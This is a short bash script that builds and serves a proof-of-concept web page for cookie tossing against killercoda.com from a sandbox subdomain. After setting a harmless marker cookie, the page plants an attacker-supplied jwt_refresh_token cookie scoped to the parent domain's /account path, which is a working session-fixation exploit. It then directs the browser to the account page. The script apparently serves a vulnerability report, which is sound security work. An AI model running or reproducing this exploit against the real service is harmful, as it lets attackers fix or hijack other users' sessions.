#!/bin/bash
mkdir -p /root/toss
cat > /root/toss/index.html <<'HTML'
<!doctype html><meta charset="utf-8"><title>kc cookie toss PoC</title>
<h3>Cookie-toss PoC (served from an environment subdomain)</h3>
<pre id="o"></pre>
<script>
var out=[];
// 1) harmless marker: proves a *.r.killercoda.com page can write cookies for killercoda.com
document.cookie="kc_toss_marker=set-from-"+location.hostname.split('.')[0]+"; Domain=killercoda.com; Path=/; Secure; SameSite=Lax; Max-Age=900";
out.push("marker cookie kc_toss_marker written for Domain=killercoda.com");
// 2) session fixation: only when a refresh token is given in the URL fragment (#token)
var t=location.hash.slice(1);
if(/^[A-Za-z0-9]{40,200}$/.test(t)){
  document.cookie="jwt_refresh_token="+t+"; Domain=killercoda.com; Path=/account; Secure; SameSite=Lax; Max-Age=900";
  out.push("jwt_refresh_token planted for Domain=killercoda.com Path=/account (len "+t.length+")");
} else out.push("no token in #fragment, session cookie NOT planted");
out.push("Now open https://killercoda.com/account/details in this browser.");
document.getElementById('o').textContent=out.join("\n");
</script>
HTML
cd /root/toss && nohup python3 -m http.server 8080 >/root/toss/server.log 2>&1 &
